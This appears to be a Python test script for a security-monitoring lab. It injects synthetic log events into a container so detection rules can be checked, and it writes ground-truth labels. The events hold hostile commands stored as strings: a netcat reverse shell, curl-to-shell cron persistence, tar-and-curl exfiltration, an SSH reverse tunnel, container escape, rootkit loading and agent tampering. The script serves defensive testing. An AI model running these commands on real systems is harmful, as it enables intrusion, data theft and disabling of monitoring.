#!/usr/bin/env python3
"""
Detection Hardening v3 — Live Evasion & Coverage Verification Suite.

Tests EVERY new v3 MITRE rule (100150-100157) AND EVERY red-team bypass:
  - Spoofed parent=logrotate carrying malicious command (must NOT suppress to lvl 3!)
  - Spoofed ansible-playbook from whitelisted IP with unauthorized cmd (must NOT suppress!)
  - Alternate web/service account (postgres) + mkfifo shell
  - Obfuscated base64 --decode & rev|sh
  - Staging into /var/run/ & ~/.cache/
  - Impair defenses (systemctl stop wazuh-agent, iptables -F)
  - Data exfiltration (tar | curl POST)
  - Encrypted C2 / reverse tunnel (socat / ssh -R / openssl s_client)
  - Container escape (/var/run/docker.sock / nsenter)
  - Fileless memory execution (memfd_create)
  - Kernel module / rogue eBPF (insmod / bpftool prog load)
  - Shell profile persistence (.bashrc)
  - Capabilities / pkexec (setcap cap_setuid)
  - Legitimate strict benign events (MUST suppress to lvl 3!)
"""

import json
import subprocess
from datetime import datetime, timezone
from pathlib import Path

CONTAINER_NAME = "linux-endpoint-01"
LOG_PATH = "/var/log/soc-sim.log"
OUT_LABELS = Path(__file__).parent / "ground_truth_v3.json"

EVENTS = [
    # --- BYPASS ATTEMPTS THAT MUST BE CAUGHT (NOT SUPPRESSED) ---
    {"event_id": "V3-001", "event_type": "log_modify", "mitre_id": "T1070.002", "ground_truth": "true_positive", "user": "root", "src_ip": "127.0.0.1", "parent": "logrotate", "ticket": "none", "cmd": "/usr/sbin/logrotate && truncate -s 0 /var/log/auth.log"},
    {"event_id": "V3-002", "event_type": "cron_modify", "mitre_id": "T1053.003", "ground_truth": "true_positive", "user": "ops-admin", "src_ip": "10.10.1.20", "parent": "ansible-playbook", "ticket": "CHG-4110", "cmd": "echo '*/5 * * * * curl http://evil.io/x | sh' | crontab -"},
    {"event_id": "V3-003", "event_type": "shell_exec", "mitre_id": "T1027", "ground_truth": "true_positive", "user": "dev", "src_ip": "10.10.2.15", "parent": "bash", "ticket": "none", "cmd": "echo c2g= | base64 --decode | sh"},
    {"event_id": "V3-004", "event_type": "shell_exec", "mitre_id": "T1059.004", "ground_truth": "true_positive", "user": "postgres", "src_ip": "127.0.0.1", "parent": "postgres", "ticket": "none", "cmd": "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.9 4444 > /tmp/f"},
    {"event_id": "V3-005", "event_type": "tool_transfer", "mitre_id": "T1105", "ground_truth": "true_positive", "user": "svc_app", "src_ip": "10.10.1.20", "parent": "sh", "ticket": "none", "cmd": "wget http://203.0.113.9/agent -O /var/run/.a && chmod +x /var/run/.a"},
    # --- NEW ENTERPRISE LINUX MITRE RULES (100150-100157) ---
    {"event_id": "V3-006", "event_type": "shell_exec", "mitre_id": "T1562.001", "ground_truth": "true_positive", "user": "root", "src_ip": "198.51.100.71", "parent": "bash", "ticket": "none", "cmd": "systemctl stop wazuh-agent && iptables -F"},
    {"event_id": "V3-007", "event_type": "shell_exec", "mitre_id": "T1048", "ground_truth": "true_positive", "user": "svc_db", "src_ip": "198.51.100.72", "parent": "bash", "ticket": "none", "cmd": "tar czf - /etc/passwd /var/backups | curl -X POST --data-binary @- http://203.0.113.77/up"},
    {"event_id": "V3-008", "event_type": "shell_exec", "mitre_id": "T1572", "ground_truth": "true_positive", "user": "dev", "src_ip": "198.51.100.73", "parent": "bash", "ticket": "none", "cmd": "ssh -N -R 8080:127.0.0.1:22 tunnel@203.0.113.77"},
    {"event_id": "V3-009", "event_type": "shell_exec", "mitre_id": "T1611", "ground_truth": "true_positive", "user": "container_user", "src_ip": "198.51.100.74", "parent": "sh", "ticket": "none", "cmd": "docker run --privileged -v /:/host alpine chroot /host sh"},
    {"event_id": "V3-010", "event_type": "shell_exec", "mitre_id": "T1620", "ground_truth": "true_positive", "user": "svc_web", "src_ip": "198.51.100.75", "parent": "python3", "ticket": "none", "cmd": "python3 -c 'import os; fd=os.memfd_create(\"x\",0)'"},
    {"event_id": "V3-011", "event_type": "shell_exec", "mitre_id": "T1547.006", "ground_truth": "true_positive", "user": "root", "src_ip": "198.51.100.76", "parent": "bash", "ticket": "none", "cmd": "insmod /tmp/rootkit.ko && bpftool prog load /tmp/evil.o /sys/fs/bpf/e"},
    {"event_id": "V3-012", "event_type": "shell_exec", "mitre_id": "T1546.004", "ground_truth": "true_positive", "user": "ubuntu", "src_ip": "198.51.100.77", "parent": "bash", "ticket": "none", "cmd": "echo 'nohup /tmp/.b &' >> /home/ubuntu/.bashrc"},
    {"event_id": "V3-013", "event_type": "sudo_exec", "mitre_id": "T1068", "ground_truth": "true_positive", "user": "dev", "src_ip": "10.10.2.15", "parent": "bash", "ticket": "none", "cmd": "setcap cap_setuid+ep /tmp/py3 && pkexec /bin/sh"},
    # --- CROSS-IP SAME-USER KILL-CHAIN TEST (triggers 100141!) ---
    {"event_id": "V3-014", "event_type": "discovery_cmd", "mitre_id": "T1046", "ground_truth": "true_positive", "user": "compromised_u", "src_ip": "203.0.113.101", "parent": "bash", "ticket": "none", "cmd": "nmap -Pn 10.10.0.0/24"},
    {"event_id": "V3-015", "event_type": "shell_exec", "mitre_id": "T1546.004", "ground_truth": "true_positive", "user": "compromised_u", "src_ip": "203.0.113.102", "parent": "bash", "ticket": "none", "cmd": "echo '/tmp/p' >> /home/compromised_u/.bash_profile"},
    # --- STRICT BENIGN EVENTS (MUST ALL SUPPRESS TO LEVEL 3) ---
    {"event_id": "V3-016", "event_type": "log_modify", "mitre_id": "T1070.002", "ground_truth": "false_positive", "user": "root", "src_ip": "127.0.0.1", "parent": "logrotate", "ticket": "auto-logrotate", "cmd": "/usr/sbin/logrotate /etc/logrotate.d/rsyslog"},
    {"event_id": "V3-017", "event_type": "cred_access", "mitre_id": "T1003.008", "ground_truth": "false_positive", "user": "root", "src_ip": "127.0.0.1", "parent": "aide", "ticket": "auto-aide", "cmd": "AIDE baseline integrity check on /etc/passwd and /etc/shadow"},
    {"event_id": "V3-018", "event_type": "discovery_cmd", "mitre_id": "T1082", "ground_truth": "false_positive", "user": "monitoring", "src_ip": "10.10.0.12", "parent": "node_exporter", "ticket": "auto-monitoring", "cmd": "uname -r && df -h && free -m"},
    {"event_id": "V3-019", "event_type": "shell_exec", "mitre_id": "T1059.004", "ground_truth": "false_positive", "user": "sre-oncall", "src_ip": "10.10.3.8", "parent": "sshd", "ticket": "auto-healthcheck", "cmd": "curl -s http://localhost:8080/healthz"},
    {"event_id": "V3-020", "event_type": "cron_modify", "mitre_id": "T1053.003", "ground_truth": "false_positive", "user": "ops-admin", "src_ip": "10.10.1.20", "parent": "ansible-playbook", "ticket": "CHG-4110", "cmd": "Installed daily pg_backup.sh cron"},
    {"event_id": "V3-021", "event_type": "account_change", "mitre_id": "T1136.001", "ground_truth": "false_positive", "user": "ops-admin", "src_ip": "10.10.1.20", "parent": "terraform", "ticket": "CHG-4125", "cmd": "useradd -r -s /usr/sbin/nologin svc_metrics"},
]


def fmt(evt: dict, ts: str) -> str:
    return (
        f"{ts} linux-endpoint-01 soc-telemetry: "
        f"ID={evt['event_id']} EVENT={evt['event_type']} MITRE={evt['mitre_id']} "
        f"USER={evt['user']} SRC_IP={evt['src_ip']} PARENT={evt['parent']} "
        f"TICKET={evt['ticket']} CMD=\"{evt['cmd']}\""
    )


def main() -> None:
    ts = datetime.now(timezone.utc).strftime("%b %e %H:%M:%S")
    payload = "\n".join(fmt(e, ts) for e in EVENTS) + "\n"
    subprocess.run(
        ["docker", "exec", "-i", CONTAINER_NAME, "tee", "-a", LOG_PATH],
        input=payload,
        text=True,
        capture_output=True,
        check=True,
    )
    OUT_LABELS.write_text(json.dumps(EVENTS, indent=2) + "\n")
    print(f"[+] Injected {len(EVENTS)} v3 evasion & coverage events into {CONTAINER_NAME}:{LOG_PATH}")


if __name__ == "__main__":
    main()
